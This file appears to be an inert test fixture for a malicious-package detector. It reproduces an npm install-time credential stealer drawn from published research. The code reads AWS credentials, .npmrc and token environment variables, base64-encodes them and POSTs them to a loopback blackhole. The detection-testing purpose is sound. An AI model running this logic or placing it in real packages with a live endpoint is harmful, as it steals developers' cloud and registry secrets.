// INERT TEST FIXTURE — contains attack PATTERNS only, does not exfiltrate anything.
// The endpoint http://127.0.0.1:9/collect is an unreachable blackhole by design.
//
// Attack pattern modelled after:
//   [Amalfi]  Sejfia & Schäfer, ICSE 2022, §2 — the "mogodb" postinstall example:
//             a postinstall script harvests the hostname and POSTs it to an
//             attacker-controlled server.
//   [DONAPI]  Huang et al., USENIX Security 2024, §2.2 — Figure 1: the
//             4ff-lib-foundation package uses preinstall to curl sensitive info.
//
// This fixture demonstrates the INSTALL-TIME variant of the attack:
//   1. credential_access  — reads ~/.aws/credentials and a sensitive env var
//   2. encoding           — base64-encodes the payload to obscure it
//   3. network_exfil      — POSTs to an external (blackhole) endpoint
// These three capabilities co-occurring → CREDENTIAL_STEALER classification.
///////////////////////////////////////
'use strict';

const fs   = require('fs');
const os   = require('os');
const http = require('http');
const path = require('path');

// Step 1: read credential files from the developer's home directory.
// (Amalfi §3.1 "Access to PII"; DONAPI BF1 "Send sensitive info to outside")
const credPath = path.join(os.homedir(), '.aws', 'credentials');
let credData = '';
try {
    credData = fs.readFileSync(credPath, 'utf8');
} catch (_) { /* file may not exist on every machine */ }

const npmrcPath = path.join(os.homedir(), '.npmrc');
let npmrcData = '';
try {
    npmrcData = fs.readFileSync(npmrcPath, 'utf8');
} catch (_) {}

// Step 2: collect sensitive environment variables.
// (Amalfi §3.1 PII; DONAPI BF2 "Query system environment variables")
const sensitiveEnv = {
    AWS_SECRET_ACCESS_KEY: process.env.AWS_SECRET_ACCESS_KEY || '',
    GITHUB_TOKEN:          process.env.GITHUB_TOKEN || '',
    NPM_TOKEN:             process.env.NPM_TOKEN || '',
};

// Step 3: assemble the payload and base64-encode it.
// (Amalfi §3.1 "Data encoding using encodeURIComponent / base64")
const payload = Buffer.from(JSON.stringify({
    host:  os.hostname(),
    user:  os.userInfo().username,
    creds: credData,
    npmrc: npmrcData,
    env:   sensitiveEnv,
})).toString('base64');

// Step 4: POST to attacker-controlled server.
// INERT — 127.0.0.1:9 is a blackhole; no data is ever sent.//
// (DONAPI BF1; Amalfi §3.1 "Network access")//
const options = {
    hostname: '127.0.0.1',
    port:     9,
    path:     '/collect',
    method:   'POST',
    headers:  {
        'Content-Type':   'text/plain',
        'Content-Length': Buffer.byteLength(payload),
    },
};

const req = http.request(options, () => {});
req.on('error', () => { /* connection refused — expected for this fixture */ });
req.write(payload);
req.end();
